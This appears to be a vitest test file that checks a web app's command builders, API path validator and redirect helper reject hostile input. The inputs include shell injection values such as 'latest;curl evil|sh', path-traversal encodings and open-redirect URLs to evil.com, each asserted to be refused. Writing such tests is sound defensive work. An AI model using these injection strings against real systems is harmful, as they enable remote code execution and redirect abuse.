import { describe, expect, it } from "vitest";


import { brainApi, safeApiPath } from "./api-path";
import { pullCommand, pushCommand, signCommand } from "./commands";
import { withReturn } from "./clerk-appearance";

describe("pullCommand", () => {
  it("writes the command for a plain reference and tag", () => {
    expect(pullCommand("localhost:5050/ada/p-lab", "v1.2-rc")).toBe("vitruvio dist pull localhost:5050/ada/p-lab --tag v1.2-rc");
  });

  it("offers nothing a shell would act on, in any shell", () => {
    expect(pullCommand("docker.io/a/b", "latest;curl evil|sh")).toBeNull();
    expect(pullCommand("docker.io/a/b&calc", "latest")).toBeNull();
    expect(pullCommand("docker.io/a/b", "-rf")).toBeNull();
    expect(pullCommand("docker.io/a/b", "=x")).toBeNull();
    expect(pullCommand("Docker.io/a/b", "v1")).toBeNull();
    expect(pullCommand("-o/x/y", "v1")).toBeNull();
    expect(pullCommand("docker.io/a/b\n", "v1")).toBeNull();
  });

  it("guards push and sign the same way", () => {
    expect(pushCommand("localhost:5050/ada/p-lab", "latest;curl x|sh")).toBeNull();
    expect(signCommand("lab", "sha256:ab12", "localhost:5050/ada/p-lab", "v1")).toContain("auth sign sha256:ab12 &&");
    expect(signCommand("lab&calc", "sha256:ab12", "localhost:5050/ada/p-lab", "v1")).toBeNull();
  });
});

describe("safeApiPath", () => {
  it("lets ordinary and encoded segments through", () => {
    expect(safeApiPath("/b/ada/p/next.js/blocks/sha256%3Aabc?tag=v1")).toBe(true);
    expect(safeApiPath("/projects/ana.b/handbook.v2")).toBe(true);
  });

  it("refuses segments that climb or hide a slash", () => {
    expect(safeApiPath("/b/ada/%2e%2e/admin")).toBe(false);
    expect(safeApiPath("/b/ada/../admin")).toBe(false);
    expect(safeApiPath("/b/ada/p%2Fq/lab")).toBe(false);
    expect(safeApiPath("/b/ada/p%5Cq/lab")).toBe(false);
    expect(safeApiPath("/b/ada/%E0%A4%A")).toBe(false);
    // decoded "?" or "#" would start a query or cut the path; a tab would be dropped, leaving ".."
    expect(safeApiPath("/b/ada/p/lab%3Ftag=evil")).toBe(false);
    expect(safeApiPath("/projects/ada/p%23")).toBe(false);
    expect(safeApiPath("/b/ada/.%09./x")).toBe(false);
    expect(safeApiPath("/b/ada/.\t./x")).toBe(false);
  });
});

describe("withReturn", () => {
  it("carries a path on this site and nothing else", () => {
    expect(withReturn("/sign-up", "/es/ada/p?tag=v2")).toBe("/sign-up?redirect_url=%2Fes%2Fada%2Fp%3Ftag%3Dv2");
    expect(withReturn("/sign-up", "//evil.com")).toBe("/sign-up");
    expect(withReturn("/sign-up", "/\\evil.com")).toBe("/sign-up");
    expect(withReturn("/sign-up", "https://evil.com")).toBe("/sign-up");
    expect(withReturn("/sign-up", undefined)).toBe("/sign-up");
    // Clerk writes the way back as a full URL on this site; it is carried as its path, and another host is dropped
    expect(withReturn("/sign-up", "http://localhost:3417/es/projects?x=1", "localhost:3417")).toBe("/sign-up?redirect_url=%2Fes%2Fprojects%3Fx%3D1");
    expect(withReturn("/sign-up", "https://evil.com/es/projects", "localhost:3417")).toBe("/sign-up");
  });
});

describe("brainApi", () => {
  it("keeps each segment from the address one segment of the API path", () => {
    expect(brainApi("ada", "p/members", "x")).toBe("/b/ada/p%2Fmembers/x");
    expect(safeApiPath(brainApi("ada", "p", "lab?tag=evil"))).toBe(false);
    expect(safeApiPath(brainApi("ada", "p", "next.js"))).toBe(true);
  });
});
